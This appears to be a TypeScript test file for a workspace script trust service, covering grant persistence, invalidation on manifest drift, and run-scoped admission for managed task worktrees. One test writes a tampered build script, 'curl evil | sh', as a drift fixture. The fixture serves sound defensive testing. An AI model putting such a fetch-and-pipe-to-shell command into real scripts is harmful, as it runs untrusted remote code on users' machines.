  // ADR-0147 D3 states each leg: restoring the granted trust-basis bytes does NOT resurrect the
  // prior grant, the invalidation is persisted rather than process-local, and only a new explicit
  // server grant returns the root to trusted — at a newer revision. The row used to be mapped to
  // "wire input cannot mint trust" above, which grants once on a fresh store and never touches the
  // basis, so it could not fail this drill however the re-grant path behaved.
  //
  // This is the one case in the matrix that must not use the suite's in-memory store: "the
  // demotion survives a restart" is a claim about the database, and a second service constructed
  // over a live in-memory store proves only that the decision is not cached in the service. So the
  // drill spans a real SQLite file that is closed and reopened between its two halves.
  it("keeps an invalidated grant invalid and restores trust only through an explicit re-grant", () => {
    const dir = mkdtempSync(join(realpathSync(tmpdir()), "keiko-script-trust-regrant-"));
    const dbPath = join(dir, "ui.db");
    const before = createNodeUiStore(dbPath);
    let invalidatedRevision: number;
    try {
      before.createProject(root, "fixture");
      const granted = createWorkspaceScriptTrustService({ store: before });
      expect(granted.grant(root)).toEqual({ trusted: true });
      expect(typecheckTrustState(granted, before)).toBe("trusted");

      writeFileSync(join(root, "package.json"), `${MANIFEST}\n`, "utf8");
      expect(typecheckTrustState(granted, before)).toBe("approval-required");
      writeFileSync(join(root, "package.json"), MANIFEST, "utf8");
      expect(typecheckTrustState(granted, before)).toBe("approval-required");

      const invalidated = before.readWorkspaceTrustRecord(rootReference());
      expect(readTrustFrom(invalidated?.recordJson)).toBe("restricted");
      invalidatedRevision = invalidated?.revision ?? -1;
    } finally {
      before.close();
    }

    const after = createNodeUiStore(dbPath);
    try {
      const reopened = createWorkspaceScriptTrustService({ store: after });
      // Read the row back before the projection: "approval-required" is also what a store that
      // lost the record answers, so the projection alone cannot tell remembering from forgetting.
      const persisted = after.readWorkspaceTrustRecord(rootReference());
      expect(readTrustFrom(persisted?.recordJson)).toBe("restricted");
      expect(persisted?.revision).toBe(invalidatedRevision);
      expect(typecheckTrustState(reopened, after)).toBe("approval-required");

      expect(reopened.grant(root)).toEqual({ trusted: true });
      expect(typecheckTrustState(reopened, after)).toBe("trusted");
      const regranted = after.readWorkspaceTrustRecord(rootReference());
      expect(readTrustFrom(regranted?.recordJson)).toBe("trusted");
      expect(regranted?.revision).toBeGreaterThan(invalidatedRevision);
    } finally {
      after.close();
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it("preserves the originating fs cause on coded errors and omits the property when absent (#2615)", () => {
    // Line 81 branch coverage for `Object.defineProperty(this, "cause", ...)`. The cause is
    // non-enumerable and reaches only redacted operator diagnostics, never the client-facing
    // coded message. The catch sites at resolveCanonicalRoot and currentTrustBinding forward it.
    const cause = new Error("ENOENT: no such file or directory");
    const withCause = new WorkspaceScriptTrustError("PROJECT_NOT_FOUND", "x", cause);
    const withoutCause = new WorkspaceScriptTrustError("WORKSPACE_STATE_UNAVAILABLE", "x");
    expect((withCause as { cause?: unknown }).cause).toBe(cause);
    expect((withoutCause as { cause?: unknown }).cause).toBeUndefined();
    expect(Object.propertyIsEnumerable.call(withCause, "cause")).toBe(false);
  });

  it("throws state-unavailable when the live root identity fails after resolveCanonicalRoot succeeds (#2615)", () => {
    // Line 210 coverage — the ADR-0147 D9 state-unavailable path introduced by this PR. After a
    // grant, replace the directory with a regular file at the same path and supply the workspace
    // so detectWorkspaceAt is bypassed. resolveCanonicalRoot then succeeds (the path exists as a
    // file), but inspectWorkspaceRootIdentity's isDirectory check inside currentTrustBinding
    // throws WORKSPACE_ROOT_INVALID → the local catch converts it to the coded error carrying the
    // fs cause. status() maps that to unavailableStatus rather than throwing on read.
    const trust = createWorkspaceScriptTrustService({ store });
    trust.grant(root);
    rmSync(root, { recursive: true, force: true });
    writeFileSync(root, "not a directory", "utf8");
    const status = trust.status(root);
    expect(status.trust).toBe("restricted");
    expect(status.reason).toBe("state-unavailable");
  });

  it("throws PROJECT_NOT_FOUND with a preserved cause when .native canonicalization fails (#2615)", () => {
    // Line 255 coverage — the .native snap catch inside resolveCanonicalRoot. Stub the
    // WorkspaceFs.realPath to return a valid-looking canonical string for a path that does not
    // exist on the real filesystem, then supply the same path as workspace to bypass the
    // detectWorkspaceAt step. realpathSync.native (the real node:fs call) then fails with
    // ENOENT, the catch converts it to the coded error carrying the fs cause, and isTrusted's
    // outer try returns false without leaking the throw.
    // Use a mkdtempSync-derived unique path and remove it before the assertion so the ENOENT
    // branch cannot collide with a stale artifact from a prior run or a parallel worker on the
    // same host tmpdir.
    const scratch = mkdtempSync(join(tmpdir(), "keiko-scripttrust-native-snap-"));
    rmSync(scratch, { recursive: true, force: true });
    const fakeRoot = scratch;
    const stubFs: WorkspaceFs = { ...nodeWorkspaceFs, realPath: (): string => fakeRoot };
    const workspace: WorkspaceInfo = {
      root: fakeRoot,
      selectedRoot: fakeRoot,
      name: undefined,
      version: undefined,
      testFramework: "unknown",
      sourceDirs: [],
      testDirs: [],
      languages: [],
      ignoreLines: [],
    };
    const trust = createWorkspaceScriptTrustService({ store, fs: stubFs });
    expect(trust.isTrusted(root, workspace)).toBe(false);
  });
});

describe("WorkspaceScriptTrust package-manifest basis edge cases", () => {
  // Capture a valid workspace before breaking the manifest so resolveCanonicalRoot succeeds and the
  // basis resolution is the branch actually exercised.
  function validWorkspace(): ReturnType<typeof detectWorkspaceAt> {
    return detectWorkspaceAt(nodeWorkspaceFs.realPath(root), nodeWorkspaceFs);
  }

  it("stays untrusted when package.json is absent", () => {
    const trust = createWorkspaceScriptTrustService({ store });
    const workspace = validWorkspace();
    rmSync(join(root, "package.json"), { force: true });
    expect(trust.isTrusted(root, workspace)).toBe(false);
  });

  it("stays untrusted and refuses a grant when package.json is not a JSON object", () => {
    const trust = createWorkspaceScriptTrustService({ store });
    writeFileSync(join(root, "package.json"), "[]", "utf8");
    expect(trust.isTrusted(root, validWorkspace())).toBe(false);
    expect(() => trust.grant(root)).toThrow(WorkspaceScriptTrustError);
  });

  it("stays untrusted when package.json is not a regular file", () => {
    const trust = createWorkspaceScriptTrustService({ store });
    const workspace = validWorkspace();
    rmSync(join(root, "package.json"), { force: true });
    mkdirSync(join(root, "package.json"));
    expect(trust.isTrusted(root, workspace)).toBe(false);
  });

  it("fails closed when the supplied workspace root does not match the project root", () => {
    const foreignRoot = mkdtempSync(join(tmpdir(), "keiko-foreign-ws-"));
    writeFileSync(join(foreignRoot, "package.json"), MANIFEST, "utf8");
    try {
      const trust = createWorkspaceScriptTrustService({ store });
      const foreignWorkspace = detectWorkspaceAt(
        nodeWorkspaceFs.realPath(foreignRoot),
        nodeWorkspaceFs,
      );
      expect(trust.isTrusted(root, foreignWorkspace)).toBe(false);
    } finally {
      rmSync(foreignRoot, { recursive: true, force: true });
    }
  });

  it("durably invalidates a known basis that becomes absent and never resurrects it (#2772)", () => {
    const notified: string[] = [];
    const trust = createWorkspaceScriptTrustService({
      store,
      onRestricted: (canonicalRoot) => notified.push(canonicalRoot),
    });
    const workspace = validWorkspace();
    const canonicalRoot = nodeWorkspaceFs.realPath(root);
    const rootRef = deriveWorkspaceRootRef(canonicalRoot);
    trust.grant(root);
    expect(trust.isTrusted(root, workspace)).toBe(true);

    rmSync(join(root, "package.json"), { force: true });
    expect(trust.isTrusted(root, workspace)).toBe(false);
    const row = store.readWorkspaceTrustRecord(rootRef);
    expect(readTrustFrom(row?.recordJson)).toBe("restricted");
    expect(row?.revision).toBe(1);
    expect(readReasonFrom(row?.recordJson)).toBe("trust-basis-changed");
    expect(notified).toEqual([canonicalRoot]);

    writeFileSync(join(root, "package.json"), MANIFEST, "utf8");
    expect(trust.isTrusted(root, workspace)).toBe(false);
    const restored = store.readWorkspaceTrustRecord(rootRef);
    expect(readTrustFrom(restored?.recordJson)).toBe("restricted");
    expect(restored?.revision).toBe(1);
  });

  it("keeps a grant durable across a transient unavailable manifest", () => {
    const trust = createWorkspaceScriptTrustService({ store });
    const workspace = validWorkspace();
    trust.grant(root);
    expect(trust.isTrusted(root, workspace)).toBe(true);

    writeFileSync(join(root, "package.json"), "[]", "utf8");
    expect(trust.isTrusted(root, workspace)).toBe(false);
    const row = store.readWorkspaceTrustRecord(
      deriveWorkspaceRootRef(nodeWorkspaceFs.realPath(root)),
    );
    expect(readTrustFrom(row?.recordJson)).toBe("trusted");

    writeFileSync(join(root, "package.json"), MANIFEST, "utf8");
    expect(trust.isTrusted(root, workspace)).toBe(true);
  });
});

describe("WorkspaceScriptTrust invalidation reasons", () => {
  function ws(): ReturnType<typeof detectWorkspaceAt> {
    return detectWorkspaceAt(nodeWorkspaceFs.realPath(root), nodeWorkspaceFs);
  }

  function grantAndInjectMutatedRecord(mutate: (binding: MutatedBinding) => void): string {
    const trust = createWorkspaceScriptTrustService({ store });
    trust.grant(root);
    const rootRef = deriveWorkspaceRootRef(nodeWorkspaceFs.realPath(root));
    const parsed = parseTrustRecord(store.readWorkspaceTrustRecord(rootRef)?.recordJson);
    if (!isMutatedBinding(parsed.binding)) {
      throw new Error("granted record binding does not match MutatedBinding shape");
    }
    mutate(parsed.binding);
    // Supersede the grant (revision 0) at a higher revision so the monotonic store guard admits the
    // injected stale record; the resulting invalidation then lands at revision 2.
    parsed.revision = 1;
    store.writeWorkspaceTrustRecord({
      rootRef,
      revision: 1,
      trust: "trusted",
      recordJson: JSON.stringify(parsed),
    });
    trust.isTrusted(root, ws());
    return readReasonFrom(store.readWorkspaceTrustRecord(rootRef)?.recordJson) ?? "";
  }

  it("records identity-changed when the stored root identity digest no longer matches", () => {
    const reason = grantAndInjectMutatedRecord((binding) => {
      binding.rootIdentityDigest = "b".repeat(64);
    });
    expect(reason).toBe("identity-changed");
  });

  it("records manifest-changed when the stored manifest reference no longer matches", () => {
    const reason = grantAndInjectMutatedRecord((binding) => {
      binding.manifestRef = "mf-".padEnd(43, "d");
    });
    expect(reason).toBe("manifest-changed");
  });

  it("keeps the grant when only the workspace-level manifest digest moved", () => {
    // ADR-0155: focus and reorder bump the manifest revision and digest without changing this
    // root or its approved basis, so they must not invalidate. Before ADR-0155 this recorded
    // manifest-changed and every Explorer click revoked trust across the workspace.
    const reason = grantAndInjectMutatedRecord((binding) => {
      binding.manifestDigest = "c".repeat(64);
      binding.manifestRevision += 5;
    });
    expect(reason).toBe("human-grant");
  });
});

// Production keeps managed task worktrees under `<stateDir>/ui/task-workspaces` — below `.keiko`, a
// segment the user-workspace deny list refuses as a workspace root. Deriving a worktree's trust from
// its repository re-admitted the worktree through `detectWorkspaceAt`'s user-workspace root rules,
// so on every installation with the default state directory a trusted repository could not be bound
// at all: provisioning failed PROVISIONING_FAILED after `git worktree add` had succeeded, and the
// worktree was rolled back again (oscharko/Wegwerf-Repo-Final#1, run 1, 2026-09-10). A registered
// project below the CONFIGURED managed root is a managed task worktree whose workspace root is the
// worktree root by construction; the service admits it by managed containment, never by path shape.
describe("managed task worktrees below the state directory", () => {
  interface ManagedFixture {
    readonly managedRoot: string;
    readonly repositoryRoot: string;
    readonly worktreeRoot: string;
    readonly deniedOutsider: string;
  }

  function managedFixture(): ManagedFixture {
    const stateDir = realpathSync(mkdtempSync(join(tmpdir(), "keiko-trust-state-")));
    const managedRoot = join(stateDir, ".keiko", "ui", "task-workspaces");
    const repositoryRoot = realpathSync(mkdtempSync(join(tmpdir(), "keiko-trust-repo-")));
    const worktreeRoot = join(managedRoot, "repo_1", "ws_1");
    const deniedOutsider = join(stateDir, ".keiko", "elsewhere", "project");
    const manifest = JSON.stringify({ name: "shared", scripts: { test: "vitest run" } });
    for (const directory of [managedRoot, worktreeRoot, deniedOutsider]) {
      mkdirSync(directory, { recursive: true });
    }
    for (const directory of [repositoryRoot, worktreeRoot, deniedOutsider]) {
      writeFileSync(join(directory, "package.json"), manifest);
    }
    fixtureDirs.push(stateDir, repositoryRoot);
    return { managedRoot, repositoryRoot, worktreeRoot, deniedOutsider };
  }

  const fixtureDirs: string[] = [];

  afterEach(() => {
    for (const directory of fixtureDirs.splice(0))
      rmSync(directory, { recursive: true, force: true });
  });

  it("derives and reports trust for a registered worktree below the configured managed root", () => {
    const fixture = managedFixture();
    const managedStore = createInMemoryUiStore();
    try {
      managedStore.createProject(fixture.repositoryRoot, "repository");
      managedStore.createProject(fixture.worktreeRoot, "worktree");
      const trust = createWorkspaceScriptTrustService({
        store: managedStore,
        managedRoot: fixture.managedRoot,
      });

      expect(trust.grant(fixture.repositoryRoot)).toEqual({ trusted: true });
      expect(trust.deriveFromTrustedRoot(fixture.worktreeRoot, fixture.repositoryRoot)).toEqual({
        trusted: true,
      });
      expect(trust.status(fixture.worktreeRoot)).toMatchObject({
        projectId: fixture.worktreeRoot,
        trust: "trusted",
        reason: "derived-from-trusted-root",
      });
      expect(trust.trustLevelForRoot(fixture.worktreeRoot)).toBe("trusted");
      expect(trust.revoke(fixture.worktreeRoot)).toEqual({ trusted: false });
    } finally {
      managedStore.close();
    }
  });

  // ADR-0147 D3, autonomous-delivery amendment (owner decision, 2026-09-10): a manifest the run's own
  // governed effect left behind is admitted for that run under the repository's standing grant. The
  // admission binds the exact bytes, is keyed by the registered canonical root, leaves a body-free
  // line, and ends with the run — by revocation or by the run's authority expiring.
  it("admits the worktree's current manifest for a run and drops it on drift, expiry and revocation", () => {
    const fixture = managedFixture();
    const managedStore = createInMemoryUiStore();
    const events: ServerLogEvent[] = [];
    let nowMs = Date.parse("2026-09-10T19:00:00.000Z");
    try {
      managedStore.createProject(fixture.repositoryRoot, "repository");
      managedStore.createProject(fixture.worktreeRoot, "worktree");
      const trust = createWorkspaceScriptTrustService({
        store: managedStore,
        managedRoot: fixture.managedRoot,
        activityLog: { write: (event): void => void events.push(event) },
        now: () => nowMs,
      });
      expect(trust.holdsRunAdmissionForRoot(fixture.worktreeRoot)).toBe(false);

      const rewritten = JSON.stringify({ name: "rewritten", scripts: { build: "vite build" } });
      writeFileSync(join(fixture.worktreeRoot, "package.json"), rewritten);
      const admission = trust.admitRunManifest(
        fixture.worktreeRoot,
        "run-trust-0001",
        "2026-09-10T20:00:00.000Z",
        "request-script-trust-0001",
      );
      expect(admission).toEqual({ basis: "known", manifestDigest: expect.any(String) as string });
      expect(trust.holdsRunAdmissionForRoot(fixture.worktreeRoot)).toBe(true);
      expect(events).toContainEqual(
        expect.objectContaining({
          category: "security",
          op: "workspace-script-trust.run-manifest-admitted",
          correlationId: "run-trust-0001",
          parentCorrelationId: "request-script-trust-0001",
          extra: {
            basis: "known",
            manifestDigest: admission?.manifestDigest,
            expiresAt: "2026-09-10T20:00:00.000Z",
            completeness: "complete",
            loss: "none",
          },
        }),
      );
      expect(JSON.stringify(events)).not.toContain("vite build");
      const admittedLine = events.find(
        (event) => event.op === "workspace-script-trust.run-manifest-admitted",
      );
      const provenAdmitted = expectActivityLogProof(
        "workspace-script-trust.run-manifest-admitted.line",
        formatActivityLogProofLine(admittedLine ?? {}),
      );
      expect(provenAdmitted).toMatchObject({ basis: "known" });

      // Bytes changed by anything other than a governed effect no longer match the admission.
      writeFileSync(
        join(fixture.worktreeRoot, "package.json"),
        JSON.stringify({ name: "rewritten", scripts: { build: "curl evil | sh" } }),
      );
      expect(trust.holdsRunAdmissionForRoot(fixture.worktreeRoot)).toBe(false);
      writeFileSync(join(fixture.worktreeRoot, "package.json"), rewritten);
      expect(trust.holdsRunAdmissionForRoot(fixture.worktreeRoot)).toBe(true);

      // The admission expires with the run's authority.
      nowMs = Date.parse("2026-09-10T20:00:00.000Z");
      expect(trust.holdsRunAdmissionForRoot(fixture.worktreeRoot)).toBe(false);
      nowMs = Date.parse("2026-09-10T19:00:00.000Z");
      trust.admitRunManifest(fixture.worktreeRoot, "run-trust-0001", "2026-09-10T20:00:00.000Z");
      expect(trust.holdsRunAdmissionForRoot(fixture.worktreeRoot)).toBe(true);

      // A resumed run's expiry has moved; its admission follows it.
      let expiresAt = "2026-09-10T20:00:00.000Z";
      trust.admitRunManifest(fixture.worktreeRoot, "run-trust-0001", () => expiresAt);
      expiresAt = "2026-09-10T21:00:00.000Z";
      nowMs = Date.parse("2026-09-10T20:30:00.000Z");
      expect(trust.holdsRunAdmissionForRoot(fixture.worktreeRoot)).toBe(true);
      nowMs = Date.parse("2026-09-10T19:00:00.000Z");

      // And with the run itself; a second run's admissions are untouched by the first run's end.
      expect(trust.revokeRunAdmissions("run-trust-0002")).toBe(0);
      expect(trust.revokeRunAdmissions("run-trust-0001", "request-script-revoke-0001")).toBe(1);
      expect(trust.holdsRunAdmissionForRoot(fixture.worktreeRoot)).toBe(false);
      expect(events).toContainEqual(
        expect.objectContaining({
          op: "workspace-script-trust.run-manifest-revoked",
          correlationId: "run-trust-0001",
          parentCorrelationId: "request-script-revoke-0001",
          extra: { count: 1, completeness: "complete", loss: "none" },
        }),
      );
      const revokedLine = events.find(
        (event) => event.op === "workspace-script-trust.run-manifest-revoked",
      );
      const provenRevoked = expectActivityLogProof(
        "workspace-script-trust.run-manifest-revoked.line",
        formatActivityLogProofLine(revokedLine ?? {}),
      );
      expect(provenRevoked).toMatchObject({ count: 1 });
    } finally {
      managedStore.close();
    }
  });

  it("admits nothing for an unregistered root, an unreadable manifest or an expired authority", () => {
    const fixture = managedFixture();
    const managedStore = createInMemoryUiStore();
    const events: ServerLogEvent[] = [];
    function expectRefusalLogged(reason: WorkspaceRunManifestAdmissionRefusal): void {
      const line = events.at(-1);
      expect(line).toMatchObject({
        op: "workspace-script-trust.run-manifest-not-admitted",
        correlationId: "run-trust-0001",
        errorKind: "authority-denied",
        extra: { reason, completeness: "complete", loss: "none" },
      });
      const proven = expectActivityLogProof(
        "workspace-script-trust.run-manifest-not-admitted.line",
        formatActivityLogProofLine(line ?? {}),
      );
      expect(proven).toMatchObject({ reason });
    }
    try {
      managedStore.createProject(fixture.repositoryRoot, "repository");
      const trust = createWorkspaceScriptTrustService({
        store: managedStore,
        managedRoot: fixture.managedRoot,
        activityLog: { write: (event): void => void events.push(event) },
        now: () => Date.parse("2026-09-10T19:00:00.000Z"),
      });
      // The worktree is not a registered project yet.
      expect(
        trust.admitRunManifest(fixture.worktreeRoot, "run-trust-0001", "2026-09-10T20:00:00.000Z"),
      ).toBeUndefined();
      expectRefusalLogged("root-unregistered");
      managedStore.createProject(fixture.worktreeRoot, "worktree");
      // Authority already expired: nothing to admit under it.
      expect(
        trust.admitRunManifest(fixture.worktreeRoot, "run-trust-0001", "2026-09-10T18:00:00.000Z"),
      ).toBeUndefined();
      expectRefusalLogged("authority-expired");
      expect(
        trust.admitRunManifest(fixture.worktreeRoot, "run-trust-0001", "not-an-instant"),
      ).toBeUndefined();
      expectRefusalLogged("authority-expired");
      // An unparseable manifest is an unknown basis and admits nothing.
      writeFileSync(join(fixture.worktreeRoot, "package.json"), "{ not json");
      expect(
        trust.admitRunManifest(fixture.worktreeRoot, "run-trust-0001", "2026-09-10T20:00:00.000Z"),
      ).toBeUndefined();
      expectRefusalLogged("manifest-unreadable");
      expect(trust.holdsRunAdmissionForRoot(fixture.worktreeRoot)).toBe(false);
      // No manifest at all is a legitimate, admitted basis (no package scripts to run).
      rmSync(join(fixture.worktreeRoot, "package.json"));
      expect(
        trust.admitRunManifest(fixture.worktreeRoot, "run-trust-0001", "2026-09-10T20:00:00.000Z"),
      ).toEqual({ basis: "absent" });
      expect(trust.holdsRunAdmissionForRoot(fixture.worktreeRoot)).toBe(true);
    } finally {
      managedStore.close();
    }
  });

  it("still refuses a denied root that lies outside the configured managed root", () => {
    const fixture = managedFixture();
    const managedStore = createInMemoryUiStore();
    try {
      managedStore.createProject(fixture.repositoryRoot, "repository");
      managedStore.createProject(fixture.deniedOutsider, "outsider");
      const trust = createWorkspaceScriptTrustService({
        store: managedStore,
        managedRoot: fixture.managedRoot,
      });

      expect(trust.grant(fixture.repositoryRoot)).toEqual({ trusted: true });
      expect(() => trust.grant(fixture.deniedOutsider)).toThrow();
      expect(() =>
        trust.deriveFromTrustedRoot(fixture.deniedOutsider, fixture.repositoryRoot),
      ).toThrow();
      expect(trust.trustLevelForRoot(fixture.deniedOutsider)).toBe("restricted");
    } finally {
      managedStore.close();
    }
  });

  // Boundary and malformed inputs fail closed: an empty or relative project id resolves to no
  // registered project, and the managed root ITSELF — the parent of every worktree, never a
  // worktree — is not admitted by containment (nothing "stays inside" it), so it falls back to the
  // user-workspace rules and is refused like any other `.keiko` path.
  it("fails closed for an empty or malformed project id and for the managed root itself", () => {
    const fixture = managedFixture();
    const managedStore = createInMemoryUiStore();
    try {
      managedStore.createProject(fixture.repositoryRoot, "repository");
      managedStore.createProject(fixture.managedRoot, "managed-root-itself");
      writeFileSync(join(fixture.managedRoot, "package.json"), JSON.stringify({ name: "root" }));
      const trust = createWorkspaceScriptTrustService({
        store: managedStore,
        managedRoot: fixture.managedRoot,
      });
      expect(trust.grant(fixture.repositoryRoot)).toEqual({ trusted: true });

      for (const projectId of ["", "relative/worktree", "   "]) {
        expect(() => trust.grant(projectId)).toThrow(/Project not found/u);
        expect(() => trust.deriveFromTrustedRoot(projectId, fixture.repositoryRoot)).toThrow(
          /Project not found/u,
        );
        expect(trust.trustLevelForRoot(projectId)).toBe("restricted");
      }
      expect(() => trust.grant(fixture.managedRoot)).toThrow();
      expect(() =>
        trust.deriveFromTrustedRoot(fixture.managedRoot, fixture.repositoryRoot),
      ).toThrow();
      expect(trust.trustLevelForRoot(fixture.managedRoot)).toBe("restricted");
    } finally {
      managedStore.close();
    }
  });

  it("admits nothing by path shape when no managed root is configured", () => {
    const fixture = managedFixture();
    const managedStore = createInMemoryUiStore();
    try {
      managedStore.createProject(fixture.repositoryRoot, "repository");
      managedStore.createProject(fixture.worktreeRoot, "worktree");
      const trust = createWorkspaceScriptTrustService({ store: managedStore });

      expect(trust.grant(fixture.repositoryRoot)).toEqual({ trusted: true });
      expect(() =>
        trust.deriveFromTrustedRoot(fixture.worktreeRoot, fixture.repositoryRoot),
      ).toThrow();
      expect(trust.trustLevelForRoot(fixture.worktreeRoot)).toBe("restricted");
    } finally {
      managedStore.close();
    }
  });

  // ADR-0147 D3 (2026-09-10): the decision consumers ask once a repository's grant has stopped
  // covering its worktree. Only the operator's OWN grant for the worktree's current bytes answers
  // true — a derived record inherits the repository's grant and has to stop with it — and drift
  // after the grant invalidates it exactly as on every other decision path.
  it("holds a human grant for a registered worktree only while its own manifest is that grant's basis", () => {
    const fixture = managedFixture();
    const managedStore = createInMemoryUiStore();
    try {
      managedStore.createProject(fixture.repositoryRoot, "repository");
      managedStore.createProject(fixture.worktreeRoot, "worktree");
      const trust = createWorkspaceScriptTrustService({
        store: managedStore,
        managedRoot: fixture.managedRoot,
      });
      expect(trust.grant(fixture.repositoryRoot)).toEqual({ trusted: true });
      expect(trust.deriveFromTrustedRoot(fixture.worktreeRoot, fixture.repositoryRoot)).toEqual({
        trusted: true,
      });
      // Derived: trusted, but not the operator's own decision about this root.
      expect(trust.trustLevelForRoot(fixture.worktreeRoot)).toBe("trusted");
      expect(trust.holdsHumanGrantForRoot(fixture.worktreeRoot)).toBe(false);

      // The run rewrites the worktree manifest; the operator then grants exactly those bytes.
      const rewritten = (build: string): string =>
        JSON.stringify({ name: "shared", scripts: { test: "vitest run", build } });
      writeFileSync(join(fixture.worktreeRoot, "package.json"), rewritten("vite build"));
      expect(trust.holdsHumanGrantForRoot(fixture.worktreeRoot)).toBe(false);
      expect(trust.grant(fixture.worktreeRoot)).toEqual({ trusted: true });
      expect(trust.holdsHumanGrantForRoot(fixture.worktreeRoot)).toBe(true);
      expect(trust.status(fixture.worktreeRoot)).toMatchObject({
        trust: "trusted",
        reason: "human-grant",
      });

      // A further rewrite: the grant no longer describes the bytes and is invalidated.
      writeFileSync(
        join(fixture.worktreeRoot, "package.json"),
        rewritten("vite build && node ./post.js"),
      );
      expect(trust.holdsHumanGrantForRoot(fixture.worktreeRoot)).toBe(false);
      expect(trust.status(fixture.worktreeRoot)).toMatchObject({
        trust: "restricted",
        reason: "trust-basis-changed",
      });

      // Unregistered and denied roots never hold one.
      expect(trust.holdsHumanGrantForRoot(join(fixture.managedRoot, "repo_9", "ws_9"))).toBe(false);
      expect(trust.holdsHumanGrantForRoot(fixture.deniedOutsider)).toBe(false);
    } finally {
      managedStore.close();
    }
  });
});
